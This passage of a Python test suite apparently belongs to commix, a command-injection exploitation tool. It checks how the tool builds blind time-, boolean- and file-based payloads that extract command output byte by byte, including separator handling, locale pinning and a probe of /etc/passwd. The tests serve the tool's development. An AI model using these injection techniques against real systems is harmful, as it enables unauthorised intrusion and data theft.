    self.assertEqual("cxok", self._read("cxok\n"))

  def test_an_answer_with_no_trailing_break_is_left_as_it_is(self):
    self.assertEqual("cxok", self._read("cxok"))

class AResultsBasedAnswerKeepsEachKindOfBreak(unittest.TestCase):
  """
  The page a results-based answer is read off puts every break of the output on a line of its own,
  and the markers are looked for on one line - so the breaks are marked and put back afterwards.
  Marked as one thing and put back as a newline, a carriage return the command printed came back as
  a newline: 'a\rb' was answered with 'a\nb', and a Windows line break with two of them.
  """
  TAG = "QQQQQQ"

  def _read(self, printed):
    from src.core.controller import injector
    body = "<b>" + self.TAG + self.TAG + printed + self.TAG + self.TAG + "</b>"
    class served(object):
      def read(self, *args, **kwargs):
        return body.encode(settings.DEFAULT_CODEC)
      def info(self):
        return {}
      def getcode(self):
        return 200
    found = injector.injection_results(served(), self.TAG, "cmd",
                                       settings.INJECTION_TECHNIQUE.RESULTS_BASED, "url", None, 1)
    return found[0] if found else found

  def test_a_newline_comes_back_as_one(self):
    self.assertEqual("a\nb", self._read("a\nb"))

  def test_a_carriage_return_does_not_come_back_as_a_newline(self):
    self.assertEqual("a\rb", self._read("a\rb"))

  def test_a_windows_break_comes_back_as_the_pair_it_was(self):
    self.assertEqual("a\r\nb\r\n", self._read("a\r\nb\r\n"))

  def test_the_three_kinds_in_one_answer_each_stay_what_they_were(self):
    self.assertEqual("a\nb\rc\r\nd", self._read("a\nb\rc\r\nd"))

class ByteSemantics(unittest.TestCase):
  """
  An ordinal is read off a raw byte, and a shell in a UTF-8 locale will not decode one on its own -
  'printf' answers 32767 instead of the byte's value, so every character past the first non-ASCII
  one is asked for at a position nothing is at. The locale is pinned where the byte is read, and
  where it is counted, so the length and the indexing agree on what a position means.
  """
  TECHNIQUES = ("time_based/tb_payloads.py", "boolean_based/bb_payloads.py",
                "tempfile_based/tfb_payloads.py", "file_based/fb_payloads.py",
                "results_based/rb_payloads.py")

  def _sources(self):
    root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    for name in self.TECHNIQUES:
      with open(os.path.join(root, "src", "core", "techniques", name)) as handle:
        yield name, handle.read()
    # Where the read itself lives, now that every technique asks for it through the one helper.
    with open(os.path.join(root, "src", "core", "controller", "checks.py")) as handle:
      yield "controller/checks.py", handle.read()

  def test_every_ordinal_read_pins_the_locale(self):
    from src.core.controller import checks
    self.assertIn(settings.BYTE_LOCALE + " printf '%d'", checks.byte_ordinal("${X}"))

  def test_no_technique_reads_an_ordinal_around_the_helper(self):
    """
    The pinned locale and the range the answer is brought back into are both the helper's doing,
    so a read built anywhere else gets neither.
    """
    loose = []
    for name, source in self._sources():
      if name.endswith("checks.py"):
        continue
      for line in source.splitlines():
        if "printf '%d'" in line:
          loose.append(name + ": " + line.strip()[:60])
    self.assertEqual([], loose)

  def test_the_scan_finds_the_reads_at_all(self):
    sources = dict(self._sources())
    self.assertEqual(len(self.TECHNIQUES) + 1, len(sources))
    self.assertEqual(1, sum(_.count("printf '%d'") for _ in sources.values()))
    # And the techniques do reach it, rather than having quietly stopped reading ordinals.
    callers = [_ for _ in self.TECHNIQUES if "byte_ordinal" in sources[_]]
    self.assertGreater(len(callers), 2, "only " + str(callers) + " call the helper")

  def test_an_ordinal_comes_back_as_the_byte_whichever_way_printf_signs_it(self):
    """
    'printf' hands a byte over as a plain char, signed on most builds - so bash answers -61 for the
    byte dash answers 195 for. Read as it arrives, every question about that byte is asked against
    the wrong number and the character is lost, which is what this brings back into range.
    """
    from src.core.controller import checks
    expression = checks.byte_ordinal("${X}")
    span = settings.HIGHEST_BYTE + 1
    self.assertIn("+ " + str(span) + " ) % " + str(span), expression)
    for byte in range(span):
      for answered in (byte, byte - span if byte > 127 else byte):
        self.assertEqual(byte, (answered + span) % span,
                         "byte " + str(byte) + " answered as " + str(answered))

  def test_a_shell_reads_a_high_byte_as_itself(self):
    """
    The table above is the arithmetic; this is the shells it has to hold on, bash among them -
    a shell whose 'printf' is unsigned agrees either way and would not notice the difference.
    """
    from src.core.controller import checks
    shells = [_ for _ in ("/bin/sh", "/bin/bash", "/bin/dash") if os.path.exists(_)]
    if not shells:
      self.skipTest("needs a POSIX shell")
    environment = {"LC_ALL": "C", "PATH": os.environ.get("PATH", "/bin:/usr/bin")}
    for octal, byte in (("\\303", 195), ("\\251", 169), ("\\101", 65), ("\\177", 127)):
      expression = checks.byte_ordinal("$(printf '" + octal + "')")
      for shell in shells:
        answer = subprocess.check_output([shell, "-c", "printf '%s' \"" + expression + "\""],
                                         env=environment).decode().strip()
        self.assertEqual(str(byte), answer, shell + " read byte " + str(byte) + " as " + answer)

  def test_the_piped_ordinal_parts_nothing_of_its_own(self):
    """
    Under a pipe the byte used to be read with a second statement after it, parted by a newline -
    an operator the payload is not proving, carried inside the substitution where it still counts.
    Counting the byte instead needs no second statement, and no sign either.
    """
    from src.core.techniques.time_based import tb_payloads
    settings.TARGET_OS = settings.OS.UNIX
    settings.WHITESPACES = [settings.SINGLE_WHITESPACE]
    settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = "$(", ")"
    settings.TIME_RELATED_ATTACK = True
    settings.CHECKING_PARAMETER = "P"
    settings.EXPLOITATION_PHASE = True
    for separator in ("|", "||"):
      settings.CONFIRMED_BOUNDARY = {"P": ("", "", separator, settings.SINGLE_WHITESPACE)}
      payload = tb_payloads.get_char(separator, "id", 2, 126, 5, "GET")
      self.assertTrue(payload, "no payload under " + repr(separator))
      used = set(payload) & set(";&|\n\r")
      self.assertEqual(set(separator), used, "under " + repr(separator) + " it also uses " + str(sorted(used)))
      self.assertIn("-t u1", payload)

  def test_the_file_is_transformed_through_an_unsigned_reading(self):
    """
    The output file is rewritten as one number per byte, and those numbers are what the search then
    reads - digits and spaces, so a byte of any value is asked for out of the printable pool alone
    and the pool never has to widen. Signed, 'od' answers -61 where the byte is 195, which both puts
    a character outside that pool and spends the sign on nothing.
    """
    root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    with open(os.path.join(root, "src", "core", "techniques", "tempfile_based", "tfb_payloads.py")) as handle:
      source = handle.read()
    self.assertGreater(source.count("-t u1"), 3, "the transform is not where it was")
    self.assertNotIn("-t d1", source)

  def test_the_locale_is_pinned_where_the_shell_does_the_counting(self):
    """
    A character-counting shell answers a length the byte beside it is not indexed by, so the measurement pins the locale itself.
    """
    from src.core.techniques.time_based import tb_payloads
    from src.core.techniques.tempfile_based import tfb_payloads
    from src.core.techniques.boolean_based import bb_payloads
    settings.TARGET_OS = settings.OS.UNIX
    settings.WHITESPACES = [settings.SINGLE_WHITESPACE]
    settings.TIME_RELATED_ATTACK = True
    settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = "$(", ")"
    settings.CHECKING_PARAMETER = "P"
    settings.EXPLOITATION_PHASE = True
    for separator in (";", settings.END_LINE.LF):
      settings.CONFIRMED_BOUNDARY = {"P": ("", "", separator, settings.SINGLE_WHITESPACE)}
      # Every technique that measures a real output, counted the same way and read back the same way.
      for payload in (tb_payloads.get_length(separator, "id", 1, 5, "GET"),
                      tb_payloads.cmd_execution(separator, "id", 1, 5, "GET"),
                      tb_payloads.get_char(separator, "id", 2, 126, 5, "GET"),
                      tfb_payloads.cmd_execution(separator, "id", 1, "/tmp/out.txt", 5, "GET"),
                      bb_payloads.get_length(separator, "id", 1),
                      bb_payloads.get_char(separator, "id", 2, 126)):
        # Chained with the separator under test, so the pin brings in nothing new to filter.
        self.assertIn(separator + settings.BYTE_LOCALE_EXPORTED + separator, payload)
        used = set(payload) & set(";&|\n\r")
        self.assertEqual(set(separator), used, "under " + repr(separator) + " it also uses " + str(sorted(used)))
      # Detection measures a marker commix wrote itself, which is ASCII - nothing there can disagree.
      self.assertNotIn(settings.BYTE_LOCALE, tb_payloads.decision(separator, "MARKER", 6, 5, "GET"))
      self.assertNotIn(settings.BYTE_LOCALE, tfb_payloads.decision(separator, 6, "MARKER", "/tmp/out.txt", 5, "GET"))
    # Through backticks the counting is a command of its own, so the fallback pins an exported locale in place of the filler the "&&" needs.
    settings.CMD_SUB_PREFIX = settings.CMD_SUB_SUFFIX = settings.BACKTICK_SUBSTITUTION
    try:
      for separator in ("&", "&&"):
        settings.CONFIRMED_BOUNDARY = {"P": ("", "", separator, settings.SINGLE_WHITESPACE)}
        self.assertIn(settings.BYTE_LOCALE_EXPORTED, tb_payloads.get_length(separator, "id", 1, 5, "GET"))
        self.assertIn(settings.BYTE_LOCALE_EXPORTED, tb_payloads.cmd_execution(separator, "id", 1, 5, "GET"))
        self.assertIn(settings.BYTE_LOCALE_EXPORTED, tb_payloads.get_char(separator, "id", 2, 126, 5, "GET"))
        self.assertIn(settings.BYTE_LOCALE_EXPORTED, tfb_payloads.cmd_execution(separator, "id", 1, "/tmp/out.txt", 5, "GET"))
        # Detection measures an ASCII marker, so neither fallback pins anything there.
        self.assertNotIn(settings.BYTE_LOCALE, tb_payloads.decision(separator, "MARKER", 6, 5, "GET"))
      # Boolean-based refuses '&' outright rather than reach for a second operator to hold a variable.
      self.assertEqual("", bb_payloads.get_length("&", "id", 1))
    finally:
      settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = settings.NESTING_SUBSTITUTION

  def test_a_windows_payload_is_left_alone(self):
    from src.core.techniques.time_based import tb_payloads
    was = settings.TARGET_OS
    try:
      settings.TARGET_OS = settings.OS.WINDOWS
      for separator in ("&", "&&"):
        payload = tb_payloads.decision(separator, "MARKER", 6, 5, "GET")
        self.assertNotIn(settings.BYTE_LOCALE, payload, repr(separator))
    finally:
      settings.TARGET_OS = was

  def test_every_awk_measurement_pins_the_locale(self):
    # 'length' and 'substr' count characters under gawk in a UTF-8 locale, and bytes under the C
    # one - the indexing beside them is bytes either way.
    unpinned = []
    for name, source in self._sources():
      for line in source.splitlines():
        if "awk 'BEGIN{" in line and "LC_ALL=C awk 'BEGIN{" not in line:
          unpinned.append(name + ": " + line.strip()[:60])
    self.assertEqual([], unpinned)

class PoolExpansion(unittest.TestCase):
  """
  A byte found to sit above the pool is looked for in the rest of the range a byte can be - but only
  while the pool is commix's own. A pool the user wrote out is a statement about this output, so a
  byte outside it is left unresolved instead of bought with the questions the search would cost.
  """

  def setUp(self):
    from src.core.parse import cmdline as menu
    self.menu = menu
    self.was = menu.options.charset

  def tearDown(self):
    self.menu.options.charset = self.was

  def test_commixs_own_pool_is_widened(self):
    from src.core.controller import checks
    self.menu.options.charset = None
    self.assertTrue(checks.char_pool_expands())

  def test_a_pool_the_user_wrote_out_is_not(self):
    from src.core.controller import checks
    self.menu.options.charset = "0123456789abcdef"
    self.assertFalse(checks.char_pool_expands())

  def test_that_pool_is_the_one_searched(self):
    from src.core.controller import checks
    self.menu.options.charset = "0123456789abcdef"
    self.assertEqual(sorted(ord(_) for _ in "0123456789abcdef"), sorted(checks.generate_char_pool(2)))

class CharacterPool(unittest.TestCase):
  """
  The pool the ordinal oracles search is printable ASCII, which is what output mostly is. A byte
  above it answers yes to every "is it at least N" the halving asks, so the search climbs to the
  pool's own last character - and that answer has to be checked rather than taken, or a wrong
  character is reported in the shape of a right one.
  """
  def test_the_pool_stops_at_printable_ascii(self):
    self.assertEqual(126, max(settings.CHAR_POOL_MULTI))
    self.assertEqual(126, max(settings.CHAR_POOL_SINGLE))
    self.assertIn(9, settings.CHAR_POOL_MULTI)
    self.assertIn(10, settings.CHAR_POOL_MULTI)

  def test_there_is_a_range_left_to_search_above_it(self):
    self.assertGreater(settings.HIGHEST_BYTE, max(settings.CHAR_POOL_MULTI))
    self.assertEqual(255, settings.HIGHEST_BYTE)

  def test_the_boolean_oracle_confirms_before_answering(self):
    """
    Its last step used to hand back whatever the halving settled on. A byte above the pool settles
    on the pool's top, so the answer needs asking for by name before it is believed.
    """
    import inspect
    from src.core.techniques.boolean_based import bb_handler
    source = inspect.getsource(bb_handler._byte_at)
    self.assertIn("_confirmed", source, "the span search answers without confirming")
    confirm = inspect.getsource(bb_handler._confirmed)
    self.assertIn("-eq", confirm)
    self.assertIn("HIGHEST_BYTE", confirm, "nothing searches above the pool")

  def test_the_time_based_oracle_checks_the_top_of_the_pool_from_above(self):
    import inspect
    from src.core.controller import injector
    source = inspect.getsource(injector.time_related_injection)
    self.assertIn("HIGHEST_BYTE", source, "the pool's top is accepted unchecked")

class ArithmeticConditions(unittest.TestCase):
  """
  A 'test' comparison, rewritten as arithmetic so the delay can be scaled by it instead of branching
  on it - and refused where it is not one, rather than mistranslated into something that always holds.
  """
  def test_a_numeric_comparison_translates(self):
    from src.core.techniques.time_based import tb_payloads
    for condition, expected in (("1 -eq 1", "1==1"), ("2 -ne 3", "2!=3"), ("4 -le 5", "4<=5"),
                                ("6 -lt 7", "6<7"), ("8 -ge 9", "8>=9"), ("1 -gt 0", "1>0")):
      self.assertEqual(expected, tb_payloads._arithmetic_condition(condition))

  def test_anything_else_is_refused(self):
    from src.core.techniques.time_based import tb_payloads
    for condition in ("-f /etc/passwd", "\"$x\" = \"y\"", "-n $VAR", "1 -eq $VAR"):
      self.assertIsNone(tb_payloads._arithmetic_condition(condition), condition + " was translated")

  def test_the_condition_payloads_use_it(self):
    # The separator count is the sweep's job; this is only that the arithmetic replaced the branch.
    from src.core.techniques.time_based import tb_payloads
    for separator in ("&", "&&"):
      payload = tb_payloads.condition_check(separator, "1 -eq 1", 5, "GET")
      self.assertIn("1==1", payload)
      self.assertNotIn("[ 1 -eq 1 ]", payload)

class WindowsPayloads(unittest.TestCase):
  """
  Nothing here can be run from this machine, so what is pinned is the shape: that a payload is
  built on the separators 'cmd.exe' chains with, that none is built on the ones it does not, and
  that what comes out carries no POSIX construct the shell it is written for cannot read.
  """
  CHAINS = ("&", "&&", "|", "||")
  DOES_NOT_CHAIN = (";", settings.END_LINE.LF, "\r\n")

  def setUp(self):
    self.was = settings.TARGET_OS
    settings.TARGET_OS = settings.OS.WINDOWS
    settings.WHITESPACES = [settings.SINGLE_WHITESPACE]
    settings.TIME_RELATED_ATTACK = True
    settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = "$(", ")"

  def tearDown(self):
    settings.TARGET_OS = self.was

  def test_a_payload_is_built_on_what_cmd_chains_with(self):
    from src.core.techniques.time_based import tb_payloads
    for separator in self.CHAINS:
      payload = tb_payloads.decision(separator, "MARKER", 6, 5, "GET")
      self.assertTrue(payload and payload.strip(), "nothing built under " + repr(separator))

  def test_nothing_is_built_on_what_it_does_not(self):
    # A ';' is not a separator to 'cmd.exe', and a payload built on one would read as a single word.
    from src.core.techniques.time_based import tb_payloads
    for separator in self.DOES_NOT_CHAIN:
      payload = tb_payloads.decision(separator, "MARKER", 6, 5, "GET")
      self.assertFalse(payload and payload.strip(), "built under " + repr(separator))

  def test_no_posix_construct_reaches_a_windows_payload(self):
    from src.core.techniques.time_based import tb_payloads
    for separator in self.CHAINS:
      payload = tb_payloads.decision(separator, "MARKER", 6, 5, "GET")
      for construct in ("$(", "${", "awk ", "sleep ", "/bin/"):
        self.assertNotIn(construct, payload, construct + " under " + repr(separator))

class BackticksFallback(unittest.TestCase):
  """
  The one-command forms nest one substitution inside another, which backticks cannot express - so
  a run using them keeps the older shape. It still has to produce a payload.
  """
  def test_a_payload_is_still_built_with_backticks(self):
    from src.core.techniques.time_based import tb_payloads
    settings.CMD_SUB_PREFIX = settings.CMD_SUB_SUFFIX = settings.BACKTICK_SUBSTITUTION
    try:
      for separator in ("&", "&&"):
        payload = tb_payloads.decision(separator, "MARKER", 6, 5, "GET")
        self.assertTrue(payload.strip(), "no payload under " + repr(separator))
        self.assertNotIn("awk", payload, "the nested form was used with backticks")
    finally:
      settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = "$(", ")"

  def test_what_the_rewrites_hand_back_closes_every_backtick_it_opens(self):
    """
    A backtick does not nest, so a rewrite that opens one and leaves it open runs the rest of the
    payload as the command inside it - and the shell answers nothing rather than erroring.
    """
    from src.tamper.obfuscation.posix import rev
    from src.tamper.obfuscation.generic import randomcase
    settings.CMD_SUB_PREFIX = settings.CMD_SUB_SUFFIX = settings.BACKTICK_SUBSTITUTION
    try:
      for separator in SEPARATORS:
        for script in (rev, randomcase):
          payload = stage_exploitation(separator)
          tampered = script.tamper(payload)
          self.assertEqual(tampered.count("`") % 2, 0,
                           script.__tamper__ + " left a backtick open under " + repr(separator))
    finally:
      settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = "$(", ")"

class PayloadShape(unittest.TestCase):
  def setUp(self):
    settings.TARGET_OS = settings.OS.UNIX
    settings.WHITESPACES = [settings.SINGLE_WHITESPACE]
    settings.TIME_RELATED_ATTACK = True

  def test_every_builder_hands_back_a_payload(self):
    empty = []
    for module_name, name, function, parameters in builders():
      try:
        payload = function(";", *[argument_for(_) for _ in parameters[1:]])
      except Exception:
        continue
      if isinstance(payload, str) and not payload.strip():
        empty.append(module_name + "." + name)
    self.assertEqual([], empty)

  def test_an_interpreter_payload_separates_its_statements_without_a_semicolon(self):
    # A carriage return is a line break to the interpreter and not an operator to a filter.
    from src.core.techniques.time_based import tb_payloads
    payload = tb_payloads.decision_alter_interpreter(";", "MARKER", 1, 5, "GET")
    self.assertIn("import time" + settings.END_LINE.CR, payload)

if __name__ == "__main__":
  unittest.main()

class UnreadableBytes(unittest.TestCase):
  """
  Output is read off a page, and a page is read in whatever encoding it declares - so a byte that
  encoding cannot represent used to come back as the one replacement character every unreadable
  byte shares, which is not the byte the target sent and cannot be turned back into it.
  """

  def _response(self, charset):
    class Served(object):
      def info(self):
        return {"Content-Encoding": "", "Content-Type": "text/html; charset=" + charset}
    served = Served()
    served.info = lambda: {"Content-Encoding": "", "Content-Type": "text/html; charset=" + charset}
    return served

  def test_a_byte_the_page_cannot_read_is_kept(self):
    from src.core.controller import checks
    read = checks.decode_page_body(b"x\xc3y", self._response("utf-8"))
    self.assertNotIn("�", read)
    self.assertEqual("x\xc3y", checks.restored_unreadable_bytes(read))

  def test_a_page_it_can_read_is_left_as_it_is(self):
    from src.core.controller import checks
    self.assertEqual("caf\xe9", checks.decode_page_body(b"caf\xc3\xa9", self._response("utf-8")))

  def test_only_a_byte_past_ascii_is_read_back(self):
    """
    The escape stands for a byte no encoding could read, and only a byte past ASCII is ever one -
    so an escape the output itself printed spells a character the page read perfectly well.
    """
    from src.core.controller import checks
    self.assertEqual("printed \\x41 here", checks.restored_unreadable_bytes("printed \\x41 here"))
    self.assertEqual("x\xc3y", checks.restored_unreadable_bytes("x\\xc3y"))

# eof

class MaxlenTruncation(unittest.TestCase):
  """
  Landing on the ceiling says the output reaches it, not that it ends there - every length past it
  answers the same question the same way. Handed back without a word, a run that read four of ten
  characters is indistinguishable from one that read an output four characters long.
  """

  def _handler(self):
    from src.core.techniques.boolean_based import bb_handler
    return bb_handler

  def test_the_reading_limit_is_no_part_of_the_search(self):
    """
    The doubling runs on what is plausible, and the limit is applied to the length it settles on -
    so the length reported is the output's own, and how much of it was read is said separately.
    """
    import inspect
    source = inspect.getsource(self._handler().output_length)
    self.assertIn("MAX_INFERRED_LENGTH", source)
    self.assertIn("characters long, and this run reads", source)
    self.assertIn("INCOMPLETE_OUTPUT", source)

  def test_the_time_related_reading_says_so_too(self):
    """
    The limit now belongs to the reading, against a length already known in full - so what is said
    is how long the output is and how much of it was read, not that it is longer than some bound.
    """
    import inspect
    from src.core.controller import injector
    source = inspect.getsource(injector.time_related_injection)
    self.assertIn("characters long, and this run", source)
    self.assertIn("INCOMPLETE_OUTPUT", source)

# eof

class ResolvedOrdinal(unittest.TestCase):
  """
  The halving is never asked about its own upper bound, so the pool's last character is the one
  answer it cannot give: a byte that reaches it settles one below it, and so does every byte past
  the pool. Left there, '~' comes back as '}' and a byte of 195 as either.
  """
  POOL = [9, 10] + list(range(32, 127))

  def _asks(self, byte):
    self.asked = []
    def asks(candidate):
      self.asked.append(candidate)
      return candidate <= byte
    return asks

  def test_every_byte_resolves_to_itself(self):
    from src.core.controller import injector
    for byte in (9, 10, 32, 120, 125, 126, 127, 128, 169, 195, 254, 255):
      self.assertEqual(byte, injector.resolved_ordinal(self._asks(byte), self.POOL),
                       "byte " + str(byte))

  def test_the_pools_last_character_is_asked_about(self):
    from src.core.controller import injector
    injector.resolved_ordinal(self._asks(126), self.POOL)
    self.assertIn(max(self.POOL), self.asked, "the pool's top is never asked about")

  def test_a_pool_the_user_wrote_out_is_not_widened(self):
    from src.core.controller import injector
    self.assertEqual(max(self.POOL),
                     injector.resolved_ordinal(self._asks(195), self.POOL, expands=False))

  def test_nothing_answered_resolves_to_nothing(self):
    from src.core.controller import injector
    self.assertIsNone(injector.resolved_ordinal(lambda _: False, self.POOL))

  def test_the_range_past_the_pool_costs_only_the_bytes_that_need_it(self):
    from src.core.controller import injector
    injector.resolved_ordinal(self._asks(120), self.POOL)
    plain = len(self.asked)
    injector.resolved_ordinal(self._asks(195), self.POOL)
    self.assertLess(plain, len(self.asked))
    self.assertLess(len(self.asked), plain * 3, "a high byte costs more than twice an ASCII one")

# eof

class ResolvedLength(unittest.TestCase):
  """
  Nothing caps the length search but implausibility. Capped at what the run was willing to read, it
  had an upper bound nothing had answered for - an output exactly that long settled one character
  short of itself, and one longer settled there too rather than being known to be longer.
  """

  def _asks(self, length):
    self.asked = []
    def asks(candidate):
      self.asked.append(candidate)
      return candidate <= length
    return asks

  def test_an_output_is_found_whatever_its_length(self):
    from src.core.controller import injector
    for length in (1, 2, 3, 4, 5, 8, 9, 100, 255, 10000):
      self.assertEqual(length, injector.resolved_length(self._asks(length), 1),
                       "length " + str(length))

  def test_nothing_answered_resolves_to_nothing(self):
    from src.core.controller import injector
    self.assertIsNone(injector.resolved_length(lambda _: False, 1))

  def test_an_oracle_that_agrees_with_everything_is_disbelieved(self):
    """
    Yes all the way up is not a very long output, it is an oracle answering whatever it is asked.
    """
    from src.core.controller import injector
    self.assertIsNone(injector.resolved_length(lambda _: True, 1, sanity=4096))

  def test_what_the_run_reads_is_no_part_of_finding_the_length(self):
    from src.core.controller import injector
    import inspect
    source = inspect.getsource(injector.resolved_length)
    self.assertNotIn("maxlen", source, "the reading limit is back in the search")

  def test_a_large_length_is_reached_in_fewer_steps_than_doubling_would(self):
    """
    The bracket grows by more than two at a time, so a long output is reached in fewer steps - the
    reason being a numeric oracle answers a length question in one probe, unlike a character one,
    which is why reading the length's digits instead would cost commix more than it saved.
    """
    from src.core.controller import injector
    was = settings.LENGTH_SEARCH_BASE
    try:
      settings.LENGTH_SEARCH_BASE = 2
      injector.resolved_length(self._asks(100000), 1)
      doubling = len(self.asked)
      settings.LENGTH_SEARCH_BASE = 4
      injector.resolved_length(self._asks(100000), 1)
      self.assertLess(len(self.asked), doubling, "the wider bracket saved nothing")
    finally:
      settings.LENGTH_SEARCH_BASE = was

  def test_the_cost_stays_logarithmic(self):
    from src.core.controller import injector
    injector.resolved_length(self._asks(10000), 1)
    # Doubling to bracket it, then halving back: about twice the bits of the answer.
    self.assertLess(len(self.asked), 40, "asked " + str(len(self.asked)) + " times")

class BooleanThroughAPipe(unittest.TestCase):
  """
  A pipe carries a boolean answer either way one can be read, and neither way needs a second
  operator. Off the exit status, by leaving the pipeline unterminated - the no-operation that would
  close it answers 0 whatever the test said, which is the whole answer thrown away. Printed, by
  printing the marker through the pipe and taking it from the byte the comparison picks, since
  there is no ';' to put before an 'if' and '&&' would be a separator of its own.
  """
  SEP = "|"

  def _stage(self, printed):
    stage_exploitation(self.SEP)
    settings.BOOLEAN_PRINTED_STATE = printed
    settings.EXPLOITATION_PHASE = True
    from src.core.techniques.boolean_based import bb_payloads
    return bb_payloads

  def _built(self, payloads):
    return (("detect", payloads.condition_check(self.SEP, holds=True)),
            ("decision", payloads.decision(self.SEP, "TAG", 3)),
            ("length", payloads.get_length(self.SEP, "id", 5)),
            ("char", payloads.get_char(self.SEP, "id", 2, 126)))

  def test_a_pipe_is_answered_either_way(self):
    for printed in (False, True):
      payloads = self._stage(printed)
      for name, payload in self._built(payloads):
        self.assertTrue(payload, name + " under a pipe, printed=" + str(printed))

  def test_nothing_but_the_pipe_is_used(self):
    for printed in (False, True):
      payloads = self._stage(printed)
      for name, payload in self._built(payloads):
        used = set(payload) & set(";&|\n\r")
        self.assertEqual({"|"}, used, name + " printed=" + str(printed) + " uses " + str(sorted(used)))

  def test_the_status_is_not_closed_away(self):
    """
    'terminate_payload' ends a binary separator on a command of its own, whose status is the pipeline's.
    """
    payloads = self._stage(False)
    for name, payload in self._built(payloads):
      for closing in (settings.NO_OPERATION, settings.PIPE_DRAIN):
        self.assertFalse(payload.rstrip().endswith("|" + closing),
                         name + " ends on " + repr(closing) + ", discarding the answer")

  def test_the_printed_answer_is_taken_from_the_marker(self):
    payloads = self._stage(True)
    for name, payload in self._built(payloads):
      self.assertIn(settings.BOOLEAN_MARKER, payload, name)
      self.assertIn("tail -c +$((", payload, name)
      # 'head -c 0' says the same thing and is refused outright by some builds.
      self.assertNotIn("head -c $((", payload, name)

  def test_the_byte_is_counted_unsigned(self):
    """
    No variable survives a pipe, so the byte is read where it is needed - counted rather than read
    as a character, which is the reading that holds on a build whose 'printf' signs it.
    """
    for printed in (False, True):
      payloads = self._stage(printed)
      self.assertIn("od -A n -t u1", payloads.get_char(self.SEP, "id", 2, 126))

class BooleanBasedNeverBuildsOnCRLF(unittest.TestCase):
  """
  CRLF's '\r' glues onto the end of whatever precedes it rather than acting as whitespace, which
  breaks the printed-marker 'if [ ... ]\r\nthen ...\r\nfi' construct this technique can build -
  reproduced directly against bash and dash: the closing ']\r' is read as a word '[' does not
  recognize, true or false alike, on every call. Excluded the same way 'checks.unix_separator()'
  already excludes it for the rest of the codebase.
  """
  def test_nothing_is_built_on_crlf(self):
    stage_exploitation("\r\n")
    from src.core.techniques.boolean_based import bb_payloads
    for printed in (False, True):
      settings.BOOLEAN_PRINTED_STATE = printed
      self.assertFalse(bb_payloads.condition_check("\r\n"), "condition_check printed=" + str(printed))
      self.assertFalse(bb_payloads.decision("\r\n", "TAG", 3), "decision printed=" + str(printed))
      self.assertFalse(bb_payloads.get_length("\r\n", "id", 5), "get_length printed=" + str(printed))
      self.assertFalse(bb_payloads.get_char("\r\n", "id", 2, 126), "get_char printed=" + str(printed))

  def test_the_printed_marker_construct_itself_is_never_reached_on_crlf(self):
    stage_exploitation("\r\n")
    settings.BOOLEAN_PRINTED_STATE = True
    from src.core.techniques.boolean_based import bb_payloads
    self.assertEqual("", bb_payloads._decide("\r\n", "1 -eq 1"))

# eof

class SubstitutionNesting(unittest.TestCase):
  """
  Whether a substitution can hold another one is a property of the substitution itself, so it is
  read off it rather than tracked beside it. Tracked, the two were two answers to one question: a
  run that set the flag without changing the substitution skipped the nesting form while still
  writing '$( )', which nests perfectly well.
  """

  def setUp(self):
    self.was = (settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX)

  def tearDown(self):
    settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = self.was

  def test_it_is_read_off_the_substitution_in_use(self):
    from src.core.controller import checks
    settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = "$(", ")"
    self.assertTrue(checks.substitution_nests())
    self.assertFalse(checks.using_backticks())
    settings.CMD_SUB_PREFIX = settings.CMD_SUB_SUFFIX = settings.BACKTICK_SUBSTITUTION
    self.assertFalse(checks.substitution_nests())
    self.assertTrue(checks.using_backticks())

  def test_the_branch_follows_the_substitution_and_nothing_else(self):
    from src.core.techniques.time_based import tb_payloads
    stage_exploitation("&")
    settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = "$(", ")"
    nested = tb_payloads.get_length("&", "id", 1, 5, "GET")
    settings.CMD_SUB_PREFIX = settings.CMD_SUB_SUFFIX = settings.BACKTICK_SUBSTITUTION
    stage_exploitation("&")
    settings.CMD_SUB_PREFIX = settings.CMD_SUB_SUFFIX = settings.BACKTICK_SUBSTITUTION
    plain = tb_payloads.get_length("&", "id", 1, 5, "GET")
    self.assertNotEqual(nested, plain, "the substitution in use changes nothing")
    self.assertIn("$((", nested)
    self.assertNotIn("$((", plain)

  def test_no_second_answer_is_kept_anywhere(self):
    """
    The flag this replaced could be set on its own, and a caller reading it then disagreed with the
    payload actually being written.
    """
    root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    stray = []
    for where, _, names in os.walk(os.path.join(root, "src")):
      if "thirdparty" in where.split(os.sep):
        continue
      for name in names:
        if not name.endswith(".py"):
          continue
        with open(os.path.join(where, name)) as handle:
          if "USE_BACKTICKS" in handle.read():
            stray.append(name)
    self.assertEqual([], stray)

# eof

class WindowsTargets(unittest.TestCase):
  """
  Stood in for rather than reached: nothing in this suite has a Windows target to ask, so what a
  Windows payload must and must not be made of is pinned here instead. A POSIX construct reaching
  'cmd.exe' is the failure that has no target to catch it.
  """
  POSIX_ONLY = ("$(", "${#", "od -A", "printf '%d'", "tail -c", "head -c", "sleep ",
                "LC_ALL=C", "[ ", " -le ", " -eq ")

  def _windows(self, separator):
    stage_exploitation(separator, target_os=settings.OS.WINDOWS)
    settings.TARGET_OS = settings.OS.WINDOWS
    settings.EXPLOITATION_PHASE = True

  def test_no_posix_construct_reaches_cmd_exe(self):
    from src.core.techniques.boolean_based import bb_payloads
    from src.core.techniques.time_based import tb_payloads
    from src.core.techniques.tempfile_based import tfb_payloads
    was = settings.TARGET_OS
    try:
      for separator in ("&", "&&", "|", "||"):
        self._windows(separator)
        settings.TIME_RELATED_ATTACK = False
        built = [("bb.get_char", bb_payloads.get_char(separator, "ver", 2, 126)),
                 ("bb.get_length", bb_payloads.get_length(separator, "ver", 5))]
        settings.TIME_RELATED_ATTACK = True
        built += [("tb.get_char", tb_payloads.get_char(separator, "ver", 2, 126, 5, "GET")),
